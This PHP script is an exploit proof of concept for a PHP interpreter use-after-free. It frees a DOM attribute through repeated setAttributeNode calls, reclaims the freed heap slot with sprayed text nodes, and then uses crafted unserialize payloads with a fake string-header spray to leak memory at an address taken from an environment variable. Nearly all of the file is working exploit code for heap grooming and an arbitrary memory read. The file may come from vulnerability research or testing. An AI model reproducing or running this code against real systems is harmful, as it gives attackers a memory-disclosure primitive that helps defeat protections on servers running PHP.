<?php
// 22447 read — DOM setAttributeNode xmlAttr UAF + unserialize arData read
//
// Free: xmlFreeProp frees attr2's xmlAttr (96 bytes, bin #9) during Call 4.
// Use: dom_objects_free_storage reads node->type at offset 8 during shutdown.
//
// Strategy: trigger DOM UAF, reclaim 96-byte slot with safe 0x01 fill,
// force $attribute2 destruction in shutdown function (use_site → stale_ptr_hit),
// then use unserialize arData trick (bin-320) to read READ_TARGET_ADDR.

error_reporting(0);

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

class X {
    public static int $x_count = 0;
    public static array $spray = [];
    public static bool $sprayed = false;

    public function __destruct() {
        self::$x_count++;
        if (self::$x_count > 128) return;
        @unserialize('a:1:{i:0;s:4:"AAAA";}');
        @unserialize('a:2:{i:0;O:5:"Probe":0:{};i:0;i:0;}');
    }
}

class Probe {
    public static int $p_count = 0;
    public static bool $leaked = false;

    public function __destruct() {
        self::$p_count++;
        if (self::$p_count > 55) return;
        if (self::$p_count <= 50) return;

        if (!X::$sprayed) {
            X::$sprayed = true;
            $target = $GLOBALS['target'];
            $str_ptr = $target - 16;
            $addr_bytes = pack("P", $str_ptr);

            $base = str_repeat("\x00", 295);
            for ($j = 0; $j < 8; $j++) {
                $base[40 + $j] = $addr_bytes[$j];
            }
            $base[48] = "\x06";
            $base[49] = "\x00";

            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
        }

        if (self::$leaked) return;

        foreach ([259, 261, 264, 266, 269, 271, 274, 276,
                  279, 281, 284, 286, 289, 291, 294, 296] as $r) {
            $result = @unserialize("a:1:{i:0;R:$r;}");
            if (!is_array($result) || !isset($result[0])) continue;
            $val = $result[0];
            if (!is_string($val)) continue;

            $raw_len = strlen($val);
            $val_bytes = substr($val, 0, 8);
            if (strlen($val_bytes) < 8) continue;

            $len_bytes = pack("P", $raw_len);
            echo bin2hex($len_bytes . $val_bytes);
            self::$leaked = true;
            return;
        }
    }
}

// === Trigger DOM UAF ===
$dom1 = Dom\HTMLDocument::createEmpty();
$attribute1 = $dom1->createAttribute("my-attribute");
$container = $dom1->appendChild($dom1->createElement("container"));
$attribute2 = $dom1->createAttribute("my-attribute");
$attribute4 = $dom1->createAttributeNS("urn:a", "my-attribute");
$container->setAttributeNode($attribute1);
$container->setAttributeNode($attribute4);
@$container->setAttributeNode($attribute2);
@$container->setAttributeNode($attribute1);  // FREE attr2 (96 bytes)

// === Reclaim 96-byte slot with safe data ===
$safe = str_repeat("\x01", 95);
$dom_spray = [];
for ($i = 0; $i < 4000; $i++) {
    $dom_spray[] = $dom1->createTextNode($safe);
}

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $dom_spray;

// === Shutdown: trigger use_site, then read ===
register_shutdown_function(function() {
    // Force DOM object destruction → use_site (php_dom.c:1484) → stale_ptr_hit
    $GLOBALS['attribute2'] = null;

    // Unserialize read trick (bin-320 arData, independent of 96-byte DOM UAF)
    $n = 128;
    $payload = "a:" . ($n * 2) . ":{";
    for ($i = 0; $i < $n; $i++) {
        $payload .= "i:$i;O:1:\"X\":0:{}";
        $payload .= "i:$i;i:0;";
    }
    $payload .= "}";
    @unserialize($payload);

    exit(0);
});
